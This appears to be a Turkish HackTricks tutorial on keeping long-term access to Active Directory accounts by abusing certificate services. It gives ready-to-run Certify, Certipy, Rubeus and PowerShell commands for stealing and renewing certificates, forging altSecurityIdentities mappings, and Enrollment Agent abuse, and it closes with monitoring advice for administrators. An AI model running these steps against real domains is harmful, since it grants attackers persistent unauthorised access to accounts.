# <span class="translation-source-anchor" id="ad-cs-account-persistence"></span>AD CS Hesap Kalıcılığı

{{#include ../../../banners/hacktricks-training.md}}

**Bu, [https://specterops.io/assets/resources/Certified_Pre-Owned.pdf](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf) tarafından yürütülen kapsamlı araştırmanın hesap kalıcılığı bölümlerinin kısa bir özetidir.**<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="understanding-active-user-credential-theft-with-certificates--persist1"></span>Sertifikalarla Etkin Kullanıcı Kimlik Bilgilerinin Çalınmasını Anlama – PERSIST1

Etki alanı kimlik doğrulamasına izin veren bir sertifikanın kullanıcı tarafından talep edilebildiği bir senaryoda, saldırgan bu sertifikayı talep edip çalarak ağdaki kalıcılığını sürdürebilir. Varsayılan olarak, Active Directory’deki `User` şablonu bu tür taleplere izin verir; ancak bazen devre dışı bırakılmış olabilir.<sup>[[3]](#references)[[7]](#references)</sup>

Etkin şablonları aramak ve istemci kimlik doğrulamasına izin veren bir sertifika talep etmek için [Certify](https://github.com/GhostPack/Certify) veya [Certipy](https://github.com/ly4k/Certipy) kullanabilirsiniz:

```bash
# Enumerate client-auth capable templates
Certify.exe find /clientauth

# Newer Certify 2.0 syntax with filtering to enabled client-auth templates
Certify.exe enum-templates --filter-enabled --filter-client-auth --hide-admins

# Request a user cert from an Enterprise CA (current user context)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User

# Using Certipy (RPC/DCOM/WebEnrollment supported). Saves a PFX by default
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' -template 'User' -out user.pfx
```

Bir sertifikanın gücü, sertifika geçerli kaldığı sürece parola değişikliklerinden bağımsız olarak ait olduğu kullanıcı kimliğini doğrulayabilmesinden gelir.

PEM’i PFX’e dönüştürüp bir TGT almak için kullanabilirsiniz:

```bash
# Convert PEM returned by Certify to PFX
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx

# Use certificate for PKINIT and inject the TGT
Rubeus.exe asktgt /user:john /certificate:C:\Temp\cert.pfx /password:CertPass! /ptt

# Or with Certipy
certipy auth -pfx user.pfx -dc-ip 10.0.0.10
```

> Not: Diğer tekniklerle birlikte kullanıldığında (THEFT bölümlerine bakın), sertifika tabanlı kimlik doğrulama LSASS’e dokunmadan ve hatta ayrıcalık yükseltilmemiş bağlamlardan kalıcı erişim sağlar.

## <span class="translation-source-anchor" id="gaining-machine-persistence-with-certificates---persist2"></span>Sertifikalarla Makinede Kalıcılık Sağlama - PERSIST2

Bir saldırganın ana bilgisayarda yükseltilmiş ayrıcalıkları varsa, varsayılan `Machine` şablonunu kullanarak ele geçirilmiş sistemin makine hesabı adına sertifika kaydedebilir. Makine kimliğiyle kimlik doğrulaması, yerel hizmetlerde S4U2Self kullanımını sağlar ve ana bilgisayarda kalıcı erişim sağlayabilir:<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Request a machine certificate as SYSTEM
Certify.exe request /ca:dc.theshire.local\theshire-DC-CA /template:Machine /machine

# Authenticate as the machine using the issued PFX
Rubeus.exe asktgt /user:HOSTNAME$ /certificate:C:\Temp\host.pfx /password:Passw0rd! /ptt
```

## <span class="translation-source-anchor" id="extending-persistence-through-certificate-renewal---persist3"></span>Sertifika Yenileme Yoluyla Kalıcılığı Uzatma - PERSIST3

Sertifika şablonlarının geçerlilik ve yenileme sürelerini kötüye kullanmak, saldırganın uzun süreli erişimini sürdürmesini sağlar. Daha önce verilmiş bir sertifikanız ve özel anahtarınız varsa, sona ermeden önce yenileyerek özgün sorumluya bağlı ek talep izleri bırakmadan yeni ve uzun ömürlü bir kimlik bilgisi edinebilirsiniz.<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Renewal with Certipy (works with RPC/DCOM/WebEnrollment)
# Provide the existing PFX and target the same CA/template when possible
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
            -template 'User' -pfx user_old.pfx -renew -out user_renewed.pfx

# Native Windows renewal with certreq
# (use the serial/thumbprint of the cert to renew; reusekeys preserves the keypair)
certreq -enroll -user -cert <SerialOrID> renew [reusekeys]
```

> Operasyonel ipucu: Saldırganın elindeki PFX dosyalarının geçerlilik sürelerini takip edin ve erkenden yenileyin. Yenileme, güncellenmiş sertifikaların modern SID eşleme uzantısını içermesini de sağlayabilir; böylece daha katı DC eşleme kuralları altında kullanılabilir kalırlar (sonraki bölüme bakın).

## <span class="translation-source-anchor" id="planting-explicit-certificate-mappings-altsecurityidentities--persist4"></span>Açık Sertifika Eşlemeleri Yerleştirme (altSecurityIdentities) – PERSIST4

Hedef hesabın `altSecurityIdentities` özniteliğine yazabiliyorsanız, saldırganın denetimindeki bir sertifikayı açıkça bu hesaba eşleyebilirsiniz. Bu eşleme parola değişikliklerinden etkilenmez ve güçlü eşleme biçimleri kullanıldığında modern DC zorunlu kılma kuralları altında da çalışmaya devam eder.<sup>[[2]](#references)</sup>

Üst düzey akış:

1. Denetiminizde olan bir istemci kimlik doğrulama sertifikası edinin veya verin (ör. `User` şablonuna kendi adınıza kaydolun).
2. Sertifikadan güçlü bir tanımlayıcı çıkarın (Issuer+Serial, SKI veya SHA1-PublicKey).
3. Bu tanımlayıcıyı kullanarak kurban sorumlusunun `altSecurityIdentities` özniteliğine açık bir eşleme ekleyin.
4. Sertifikanızla kimlik doğrulaması yapın; DC, açık eşleme aracılığıyla sertifikayı kurbanla eşler.

Güçlü bir Issuer+Serial eşlemesi kullanan örnek (PowerShell):

```powershell
# Example values - reverse the issuer DN and serial as required by AD mapping format
$Issuer  = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SerialR = '1200000000AC11000000002B' # reversed byte order of the serial
$Map     = "X509:<I>$Issuer<SR>$SerialR"

# Add mapping to victim. Requires rights to write altSecurityIdentities on the object
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

Ardından PFX’inizle kimlik doğrulaması yapın. Certipy doğrudan bir TGT alır:

```bash
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10

# If PKINIT is unavailable on the DC, reuse the same persisted cert via Schannel/LDAPS
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell
```

### <span class="translation-source-anchor" id="building-strong-altsecurityidentities-mappings"></span>Güçlü `altSecurityIdentities` Eşlemeleri Oluşturma

Uygulamada, saldırganın elindeki bir sertifikadan oluşturulması en kolay güçlü biçimler **Issuer+Serial** ve **SKI** eşlemeleridir. Bu, DC'lerin varsayılan olarak **Tam Uygulama** moduna geçtiği ve zayıf eşlemelerin güvenilir olmaktan çıktığı **11 Şubat 2025** sonrasında önemlidir.<sup>[[1]](#references)</sup>

```bash
# Extract issuer, serial and SKI from a cert/PFX
openssl pkcs12 -in attacker_user.pfx -clcerts -nokeys -out attacker_user.crt
openssl x509 -in attacker_user.crt -noout -issuer -serial -ext subjectKeyIdentifier
```

```powershell
# Example strong SKI mapping for a user or computer object
$Map = 'X509:<SKI>9C4D7E8A1B2C3D4E5F60718293A4B5C6D7E8F901'
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
# Set-ADComputer -Identity 'WS01$' -Add @{altSecurityIdentities=$Map}
```

Notlar
- Yalnızca güçlü eşleme türlerini kullanın: `X509IssuerSerialNumber`, `X509SKI` veya `X509SHA1PublicKey`. Zayıf biçimler (Subject/Issuer, yalnızca Subject, RFC822 e-posta) kullanımdan kaldırılmıştır ve DC ilkeleri tarafından engellenebilir.
- Eşleme hem **kullanıcı** hem de **bilgisayar** nesnelerinde çalışır; bu nedenle bir bilgisayar hesabının `altSecurityIdentities` özniteliğine yazma erişimi, o makine kimliğini kalıcı kılmak için yeterlidir.
- Sertifika zinciri, DC'nin güvendiği bir kök sertifikaya dayanmalıdır. NTAuth içindeki kurumsal CA'lara genellikle güvenilir; bazı ortamlarda genel CA'lara da güvenilir.
- DC'de Smart Card Logon EKU'su bulunmadığı veya `KDC_ERR_PADATA_TYPE_NOSUPP` döndürdüğü için PKINIT başarısız olsa bile Schannel kimlik doğrulaması kalıcılık için kullanışlı olmaya devam eder.

#### <span class="translation-source-anchor" id="2025-issuersid-explicit-mappings"></span>2025 ve sonrası `Issuer/SID` açık eşlemeleri

**Windows Server 2022 ve üzeri** etki alanı denetleyicilerinde, **9 Eylül 2025** güvenlik güncelleştirmesiyle yamalanmış olan Microsoft, aynı CA'dan sertifika yeniden verildiğinde de çalışmaya devam ettiği için kalıcılık açısından cazip olan başka bir güçlü açık eşleme biçimi ekledi:<sup>[[6]](#references)</sup>

```powershell
# Same issuer formatting rules as Issuer+Serial
$Issuer = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SID    = 'S-1-5-21-1111111111-2222222222-3333333333-1105'
$Map    = "X509:<I>$Issuer<SID>$SID"
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

İşleyiş bakımından bu, eski güçlü biçimlerden farklıdır:
- `Issuer+Serial`, **tek bir sertifikayı tam olarak** sabitler.
- `SKI` / `SHA1-PUKEY`, **tek bir anahtar çiftini** sabitler.
- `Issuer/SID`, **veren CA'yı ve hedef SID'yi** sabitler; böylece aynı CA'dan yenilenen veya yeniden verilen sertifikalar, `altSecurityIdentities` yeniden yazılmadan çalışmaya devam eder.

Gereksinimler ve uyarılar
- Oturum açma için sunulan sertifika, SID güvenlik uzantısında hedef hesap SID'sini gerçekten içermelidir.
- Bu biçim, SID uzantısını içermeyen `ESC9` / `ESC16` türü sertifikalarda işe yaramaz; bu durumlarda `Issuer+Serial`, `SKI` veya `SHA1-PUKEY` kullanın.

Zayıf açık eşlemeler ve saldırı yolları hakkında daha fazla bilgi için:


{{#ref}}
domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="enrollment-agent-as-persistence--persist5"></span>Kalıcılık için Enrollment Agent – PERSIST5

Geçerli bir Certificate Request Agent/Enrollment Agent sertifikası elde ederseniz, kullanıcılar adına istediğiniz zaman oturum açma özellikli yeni sertifikalar oluşturabilir ve aracı PFX dosyasını çevrimdışı bir kalıcılık belirteci olarak saklayabilirsiniz. Kötüye kullanım iş akışı:<sup>[[7]](#references)</sup>

```bash
# Request an Enrollment Agent cert (requires template rights)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:"Certificate Request Agent"

# Mint a user cert on behalf of another principal using the agent PFX
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User \
                   /onbehalfof:CORP\\victim /enrollcert:C:\Temp\agent.pfx /enrollcertpw:AgentPfxPass

# Or with Certipy
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
           -template 'User' -on-behalf-of 'CORP/victim' -pfx agent.pfx -out victim_onbo.pfx
```

Bu kalıcılığı ortadan kaldırmak için aracı sertifikasının iptal edilmesi veya şablon izinlerinin kaldırılması gerekir.

Operasyonel notlar
- `Certipy`'nin güncel sürümleri hem `-on-behalf-of` hem de `-renew` seçeneklerini destekler; böylece Enrollment Agent PFX dosyasını elinde bulunduran bir saldırgan, özgün hedef hesaba yeniden dokunmadan uç sertifikalar oluşturabilir ve daha sonra bunları yenileyebilir.<sup>[[4]](#references)</sup>
- PKINIT tabanlı TGT alımı mümkün değilse, sonuçta elde edilen başkası adına düzenlenmiş sertifika yine Schannel kimlik doğrulaması için kullanılabilir: `certipy auth -pfx victim_onbo.pfx -dc-ip 10.0.0.10 -ldap-shell`.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="using-persisted-certificates-when-pkinit-fails"></span>PKINIT Başarısız Olduğunda Kalıcı Sertifikaları Kullanma

DC'de Akıllı Kartla Oturum Açma'yı destekleyen bir sertifika yoksa, PKINIT üzerinden sertifika ile oturum açma işlemi `KDC_ERR_PADATA_TYPE_NOSUPP` hatasıyla başarısız olabilir. Bu, kalıcılık mekanizmasını **ortadan kaldırmaz** : aynı PFX, Schannel ile kimlik doğrulaması yapılan LDAP erişimi için çoğu zaman kullanılabilir.<sup>[[5]](#references)</sup>

```bash
# LDAPS / Schannel shell as the mapped principal
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell

# LDAP StartTLS fallback if 636 is filtered but 389/TLS is reachable
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell -ldap-scheme ldap -ldap-port 389
```

Bu, özellikle PERSIST4/PERSIST5 sonrasında kullanışlıdır; çünkü Linux/macOS üzerinden çalışmaya devam edebilir ve [gölge kimlik bilgileri](../acl-persistence-abuse/shadow-credentials.md) bırakmak veya yazılabilir temsilci atama özniteliklerini düzenlemek gibi diğer dizin kalıcılığı eylemlerini zincirleyebilirsiniz.

## <span class="translation-source-anchor" id="2025-strong-certificate-mapping-enforcement-impact-on-persistence"></span>2025 Güçlü Sertifika Eşleştirme Zorlaması: Kalıcılığa Etkisi

Microsoft KB5014754, etki alanı denetleyicilerinde Güçlü Sertifika Eşleştirme Zorlaması'nı kullanıma sundu. **11 Şubat 2025** tarihinden bu yana DC'ler, zayıf/belirsiz eşleştirmeler için varsayılan olarak **Tam Zorlama** moduna geçiyor. **9 Eylül 2025** güvenlik güncellemesinden itibaren ise yamalı DC'ler artık eski Uyumluluk modu geri dönüşünü desteklemiyor.<sup>[[1]](#references)</sup> Pratik etkileri:

- SID eşleme uzantısı bulunmayan 2022 öncesi sertifikalar, DC'ler Tam Zorlama modundayken örtük eşleştirmede başarısız olabilir. Saldırganlar, AD CS aracılığıyla sertifikaları yenileyerek (SID uzantısını elde etmek için) veya `altSecurityIdentities` içine güçlü bir açık eşleme ekerek (PERSIST4) erişimi sürdürebilir.
- Güçlü biçimleri (`Issuer+Serial`, `SKI`, `SHA1-PUKEY` ve modern DC'lerde `Issuer/SID`) kullanan açık eşlemeler çalışmaya devam eder. Zayıf biçimler (Issuer/Subject, yalnızca Subject, RFC822) engellenebilir ve kalıcılık için kullanılmamalıdır.
- Zayıf eşlemeler hâlâ çalışıyor gibi görünüyorsa, bunu güvenilir ve uzun vadeli bir kalıcılık yolu olarak değil, yamalanmamış veya farklı yapılandırılmış bir DC'ye denk gelmiş olduğunuz şeklinde değerlendirin.
- SID uzantısını devre dışı bırakan `ESC9` / `ESC16` tarzı sertifika verme yolları `Issuer/SID` eşlemesini kullanılamaz hâle getirir. Bu nedenle pratik kalıcılık seçeneği olarak yedek güçlü eşlemeler veya normal bir şablon üzerinden yenileme öne çıkar.

Yöneticiler şunları izlemeli ve bunlarla ilgili uyarı oluşturmalıdır:
- `altSecurityIdentities` değişiklikleri ile Kayıt Temsilcisi ve Kullanıcı sertifikalarının verilmesi/yenilenmesi.
- Başkası adına yapılan istekler ve olağandışı yenileme düzenleri için CA sertifika verme günlükleri.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Microsoft Desteği – KB5014754: Windows etki alanı denetleyicilerinde sertifika tabanlı kimlik doğrulama değişiklikleri](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [2] [SpecterOps – ADCS ESC14 Kötüye Kullanım Tekniği](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [3] [GhostPack/Certify Wiki – Hesap Kalıcılığı Teknikleri](https://github.com/GhostPack/Certify/wiki/2-%E2%80%90-Account-Persistence-Techniques)
- [4] [Certipy Wiki – Komut Başvurusu](https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference)
- [5] [Almond Offensive Security – PKINIT desteklenmediğinde sertifikalarla kimlik doğrulama](https://offsec.almond.consulting/authenticating-with-certificates-when-pkinit-is-not-supported.html)
- [6] [Microsoft Community Hub – Yeni bir Issuer/SID AltSecID tanıtımı](https://techcommunity.microsoft.com/blog/publicsectorblog/introducing-a-new-issuersid-altsecid/4454231)
- [7] [SpecterOps – Sertifikalı ve Kullanıma Hazır: Active Directory Certificate Services'ı Kötüye Kullanma](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)

{{#include ../../../banners/hacktricks-training.md}}
